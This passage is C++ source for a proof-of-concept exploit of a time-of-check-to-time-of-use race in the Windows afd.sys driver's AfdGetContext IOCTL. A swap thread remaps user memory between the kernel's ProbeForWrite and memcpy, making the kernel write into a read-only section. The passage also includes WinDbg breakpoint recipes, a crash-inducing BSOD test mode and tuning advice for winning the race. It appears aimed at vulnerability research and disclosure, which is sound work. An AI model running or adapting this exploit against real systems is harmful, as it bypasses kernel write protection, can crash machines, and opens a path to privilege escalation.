       We only lock the first page of each stable view -- enough to anchor the
       PXE/PPE/PDE/PTE hierarchy for the baseline !pte; CTX_SIZE pages get
       touched by the swap thread once the race starts.
    */
    {
        SIZE_T minWS = 0, maxWS = 0;
        GetProcessWorkingSetSize(GetCurrentProcess(), &minWS, &maxWS);
        /* Ensure minimum covers our two locked pages (one page each). */
        SIZE_T needed = minWS + PAGE_SZ * 2;
        SetProcessWorkingSetSize(GetCurrentProcess(), needed, maxWS ? maxWS : needed * 4);
        if (!VirtualLock(decoy_view, PAGE_SZ))
            printf("  [WARN] VirtualLock(decoy_view) failed: %lu (pages may be trimmed)\n",
                GetLastError());
        /*
           Lock target_view (the RO stable view) so the PT hierarchy stays resident
           and !pte shows a valid UR-V entry during the WinDbg pause.
           VirtualLock works on PAGE_READONLY mappings -- it pins the page, not
           the protection.  The PTE will still show UR (no W bit) after locking.
        */
        if (!VirtualLock(target_view, PAGE_SZ))
            printf("  [WARN] VirtualLock(target_view) failed: %lu (pages may be trimmed)\n",
                GetLastError());
        /*
           probe_va is continuously remapped by the swap thread, so it can't be
           locked here.  Its PTEs will be valid during the race when the swap
           thread is actively mapping/unmapping it.
        */
    }

    /*
       Initial physical page baseline
       Touch all views to bring them into the working set, then record the
       baseline PFNs before the race.  After a confirmed win, probe_va's PFN
       should match target_view's PFN (both pointing to sec_target's page).
    */
    memset(decoy_view, 0xAA, CTX_SIZE);  /* touch decoy pages into working set */
    memset(target_reset, TARGET_SENTINEL, CTX_SIZE);  /* init sentinel via RW view */
    memset(probe_va, 0xAA, CTX_SIZE);  /* probe_va currently aliases decoy */

    WSFlags ws_probe_base = GetWSFlags(probe_va);
    WSFlags ws_decoy_base = GetWSFlags(decoy_view);
    WSFlags ws_target_base = GetWSFlags(target_view);

    /*
       PFN is not user-readable; use Shared + ShareCount to verify aliasing.
       Baseline: probe_va and decoy_view both map sec_decoy -> same physical pages
                 -> both Shared=1, ShareCount should match.
       target_view maps sec_target -> different physical pages -> different ShareCount.
    */
    printf("  Baseline sharing state (before race -- probe_va maps decoy):\n");
    printf("    probe_va    %p  Shared=%d  ShareCount=%lu  (expect == decoy)\n",
        probe_va, (int)ws_probe_base.shared, ws_probe_base.shareCount);
    printf("    decoy_view  %p  Shared=%d  ShareCount=%lu\n",
        decoy_view, (int)ws_decoy_base.shared, ws_decoy_base.shareCount);
    printf("    target_view %p  Shared=%d  ShareCount=%lu  (expect != probe_va)\n\n",
        target_view, (int)ws_target_base.shared, ws_target_base.shareCount);

    if (ws_probe_base.shareCount == ws_decoy_base.shareCount && ws_probe_base.shared)
        printf("  [OK] Baseline: probe_va and decoy_view share section (correct)\n\n");
    else
        printf("  [WARN] Baseline sharing mismatch -- check MapViewOfFileEx\n\n");

    /*
       Pre-run address display
       Print all relevant addresses so the WinDbg researcher can set breakpoints
       before the race loop begins.  The PoC then waits for Enter.
    */
    printf("  +-- Addresses for WinDbg -----------------------------------------------+\n");
    printf("  |  PID         = 0x%04lX\n", GetCurrentProcessId());
    printf("  |  BSOD mode   = %s\n", g_bsod_mode ? "ENABLED (swap→RO target; testing CR0.WP fault)" : "off (swap→RW target; normal win path)");
    printf("  |  probe_va    = %p   (passed to IOCTL; remapped decoy<->target)\n", probe_va);
    printf("  |  decoy_view  = %p   (stable alias of decoy section,  sentinel 0xDD)\n", decoy_view);
    printf("  |  target_view = %p   (FILE_MAP_READ -- stable RO view, sentinel 0xBB)\n", target_view);
    printf("  |\n");
    printf("  |  *** SECURITY BOUNDARY PROOF (PTE W-bit) ***\n");
    printf("  |  After a TOCTOU win, inspect these two PTEs:\n");
    printf("  |    !pte %p   <- probe_va  (transient RW, W bit SET during write)\n", probe_va);
    printf("  |    !pte %p   <- target_view (stable RO,  W bit ABSENT, same PFN!)\n", target_view);
    printf("  |\n");
    printf("  |  Expected output:\n");
    printf("  |    probe_va:    pfn XXXXXX  ---DA--UW-V   <- W bit: kernel wrote through here\n");
    printf("  |    target_view: pfn XXXXXX  ---DA--UR-V   <- R only: our stable usermode perm\n");
    printf("  |  Same PFN = same physical page. Kernel wrote to a physical page that our\n");
    printf("  |  stable usermode VA has NO write permission to (UR not UW).\n");
    printf("  |  Physical page is always RWX at kernel/PFN level; the PTE W bit is what\n");
    printf("  |  usermode and CR0.WP enforcement depends on. We bypassed that gate.\n");
    printf("  |\n");
    printf("  |  Cross-process witness: run observer.exe (separate window) BEFORE this.\n");
    printf("  |    observer.exe opens Local\\StrayBulletTarget with FILE_MAP_READ only.\n");
    printf("  |    It prints [OBSERVER WIN] when the kernel's write appears in its view.\n");
    printf("  |    Neither this process nor observer has a stable WRITE mapping when the\n");
    printf("  |    kernel writes; only probe_va's transient RW mapping enabled the write.\n");
    printf("  |\n");
    printf("  |  WinDbg -- required setup (kernel debugger):\n");
    printf("  |    !process 0 0 b03_poc.exe\n");
    printf("  |    .process /r /p <EPROCESS from above>\n");
    printf("  |\n");
    printf("  |  Baseline PTE state (requires kernel context):\n");
    printf("  |    !pte %p   <- probe_va    (maps decoy RW; note PFN A)\n", probe_va);
    printf("  |    !pte %p   <- decoy_view  (same section; PFN == A, W bit set)\n", decoy_view);
    printf("  |    !pte %p   <- target_view (diff section; PFN B != A, NO W bit)\n", target_view);
    printf("  |\n");
    if (g_bsod_mode) {
        printf("  |  *** BSOD-TEST MODE ACTIVE ***\n");
        printf("  |  Swap thread maps probe_va -> sec_target FILE_MAP_READ (PAGE_READONLY).\n");
        printf("  |  After ProbeForWrite validates decoy (RW, passes), swap fires:\n");
        printf("  |    probe_va PTE becomes ---DA--UR-V  (no W bit)\n");
        printf("  |  memcpy then attempts write to probe_va:\n");
        printf("  |    CR0.WP=1 -> write-protect #PF (error code 0x3: WRITE|PROTECTION)\n");
        printf("  |    If AfdGetContext SEH catches -> st=C0000005, no BSOD, AV counted\n");
        printf("  |    If NOT caught -> SYSTEM_SERVICE_EXCEPTION BSOD (unhandled sys crash)\n");
        printf("  |  NO KERNEL WIN expected in BSOD mode (write can't land via CR0.WP)\n");
        printf("  |  Watch for: spike in AV count, or system crash dump.\n");
        printf("  |\n");
    }
    printf("  |  26H1 detection breakpoint (post-memcpy at fn+0xab):\n");
    printf("  |    bp afd!AfdGetContext+0xab \".if (by(%p) != 0xbb)"
        " { .echo [KERNEL WIN];"
        " !pte %p;"
        " !pte %p;"
        " db %p L20;"
        " k; g } .else { g }\"\n",
        target_view,
        probe_va, target_view,
        target_view);
    printf("  |\n");
    printf("  |  Key: probe_va PTE shows UW-V (W bit), target_view PTE shows UR-V (no W).\n");
    printf("  |  Same PFN on both lines = physical aliasing = kernel wrote to RO stable page.\n");
    printf("  |\n");
    printf("  |  Optional per-call logging (26H1 offsets):\n");
    printf("  |    bp afd!AfdGetContext+0x93 \".echo [PROBE]; !pte %p; g\"\n", probe_va);
    printf("  |    bp afd!AfdGetContext+0xa6 \".echo [PRE-COPY]; !pte %p; g\"\n", probe_va);
    printf("  |\n");
    printf("  |  Baseline PTE check (safe now -- VirtualLock active):\n");
    printf("  |    !pte %p   <- probe_va    (maps decoy RW; PFN A, W bit)\n", probe_va);
    printf("  |    !pte %p   <- decoy_view  (locked; same section; PFN == A, W bit)\n", decoy_view);
    printf("  |    !pte %p   <- target_view (locked; diff section; PFN B, NO W bit)\n", target_view);
    printf("  |\n");
    printf("  |  After a win: probe_va PFN flips A->B  AND  target_view PFN stays B\n");
    printf("  |    Both show PFN B -- physical aliasing confirmed\n");
    printf("  |    probe_va: UW-V  /  target_view: UR-V  -- write perm boundary crossed\n");
    printf("  +-----------------------------------------------------------------------+\n\n");
    printf("  Press Enter when WinDbg breakpoints are set...");
    fflush(stdout);
    (void)getchar();
    printf("\n  Starting TOCTOU loop (%d iterations)...\n\n", max_retries);

    /* Start persistent swap thread. */
    g_swap_alive.store(true, std::memory_order_relaxed);
    g_swap_run.store(false, std::memory_order_relaxed);
    std::thread swapper(swap_thread_fn, &state);

    /* Pin main thread to core 1 (swap thread is on core 0). */
    SetThreadAffinityMask(GetCurrentThread(), 0x2);
    g_swap_run.store(true, std::memory_order_release);

    int wins_confirmed = 0;  /* pre_sample=0xDD and target written  (true TOCTOU) */
    int wins_ambiguous = 0;  /* target written but probe was unclear */
    int avs = 0;  /* C0000005 from AfdGetContext SEH handler */

    for (int iter = 0; iter < max_retries; ++iter) {

        /*
           Reset sentinels each iteration.
           decoy=0xDD  (kernel should probe this PTE)
           target=0xBB (written only if the kernel's memcpy lands here)
           target_view is FILE_MAP_READ -- use target_reset (separate RW view) to reset.
        */
        memset(decoy_view, DECOY_SENTINEL, CTX_SIZE);
        memset(target_reset, TARGET_SENTINEL, CTX_SIZE);

        /*
           Sample probe_va state just before the syscall.
           0xDD -> decoy was there at issue time -> a target write is confirmed TOCTOU
           0xBB -> target was already there -> write is ambiguous (normal copy)
           0xFF -> probe_va was unmapped (transient swap cycle)
        */
        const BYTE pre_sample = safe_read_byte(probe_va);

        IO_STATUS_BLOCK iosb{};
        NTSTATUS st = NtDeviceIoControlFile(
            afd, nullptr, nullptr, nullptr, &iosb,
            IOCTL_AFD_GET_CONTEXT,
            nullptr, 0,  /* input: ignored by AfdGetContext */
            probe_va, CTX_SIZE  /* output: ProbeForWrite + memcpy target */
        );

        if (st == (NTSTATUS)0xC0000005) {
            /*
               probe_va was unmapped mid-swap when ProbeForWrite ran.
               AfdGetContext's _C_specific_handler catches the AV; memcpy never ran.
            */
            ++avs;
        }
        else if (target_view[0] != TARGET_SENTINEL) {
            /* Kernel's memcpy wrote blob data into target section. */
            const bool confirmed = (pre_sample == DECOY_SENTINEL);
            if (confirmed) ++wins_confirmed;
            else           ++wins_ambiguous;

            printf("\n  *** [%d] %s -- kernel wrote to target section!\n",
                iter,
                confirmed ? "CONFIRMED TOCTOU (pre_sample=0xDD)"
                : "AMBIGUOUS WIN");
            printf("  pre_sample=0x%02X  st=%08X\n",
                (unsigned)pre_sample, (unsigned)st);
            print_hex("  target[0..N]", target_view, sizeof(g_sig));

            /*
               Aliasing report -- checks Shared/ShareCount immediately after win.
               probe_va may have swapped back to decoy by the time we sample;
               ShareCount mismatch doesn't invalidate the win (target_view already
               holds the kernel-written data).  Use !pte in WinDbg for the PFN.
            */
            print_aliasing_report(confirmed ? "CONFIRMED" : "AMBIGUOUS", &state);
        }

        if ((iter % 100) == 0 || iter < 5)
            printf("  [%4d] st=%08X  confirmed=%d  ambiguous=%d  avs=%d\n",
                iter, (unsigned)st, wins_confirmed, wins_ambiguous, avs);
    }

    /* Stop swap thread. */
    g_swap_run.store(false, std::memory_order_release);
    g_swap_alive.store(false, std::memory_order_release);
    swapper.join();

    SetThreadAffinityMask(GetCurrentThread(), ~(DWORD_PTR)0);

    /* Cleanup. */
    UnmapViewOfFile(probe_va);
    UnmapViewOfFile(target_view);
    UnmapViewOfFile(target_reset);
    UnmapViewOfFile(decoy_view);
    CloseHandle(sec_decoy);
    CloseHandle(sec_target);

    printf("\nResults: Confirmed=%d  Ambiguous=%d  AVs=%d  / %d total\n",
        wins_confirmed, wins_ambiguous, avs, max_retries);
    printf("  Confirmed = pre_sample 0xDD (kernel probed decoy, wrote to target)\n");
    printf("  Ambiguous = pre_sample was not 0xDD (mapping state unclear at issue time)\n");
    printf("  AVs       = C0000005 (probe_va was mid-remap when ProbeForWrite ran;\n");
    printf("              SEH handler caught it, memcpy never executed)\n");

    if (wins_confirmed == 0 && wins_ambiguous == 0)
        printf("\n  No wins yet. Tuning hints:\n"
            "    High AVs  -> swap firing too early; increase kHoldPauses in swap_thread_fn\n"
            "    0 AVs     -> kernel may have added MDL pinning (patched)\n"
            "    Try more iterations or a single-core VM to increase preemption rate\n");
}


int main(int argc, char* argv[])
{
    int retries = DEFAULT_RETRIES;
    for (int i = 1; i < argc; ++i) {
        if (_stricmp(argv[i], "--bsod-test") == 0) {
            g_bsod_mode = true;
            printf("[!] BSOD-TEST MODE: swap will use FILE_MAP_READ for target.\n");
            printf("    ProbeForWrite validates RW decoy, then probe_va becomes RO.\n");
            printf("    kernel memcpy -> write-protect #PF (CR0.WP) -> crash or AV.\n\n");
        }
        else {
            int v = atoi(argv[i]);
            if (v > 0) retries = v;
        }
    }

    printf("afd.sys TOCTOU PoC  --  IOCTL 0x%08X  --  %d retries\n\n",
        IOCTL_AFD_GET_CONTEXT, retries);
    printf("  Vulnerability: afd!AfdGetContext (fn +0x93 ProbeForWrite, fn +0xa3 memcpy)\n");
    printf("  No MDL lock between validation and copy (METHOD_NEITHER).\n\n");

    /* Open AFD endpoint; state 1 (open/unbound) sufficient for SET/GET_CONTEXT. */
    HANDLE afd = afd_open_endpoint();
    if (afd == INVALID_HANDLE_VALUE) return 1;

    run_toctou(afd, retries);

    CloseHandle(afd);
    return 0;
}
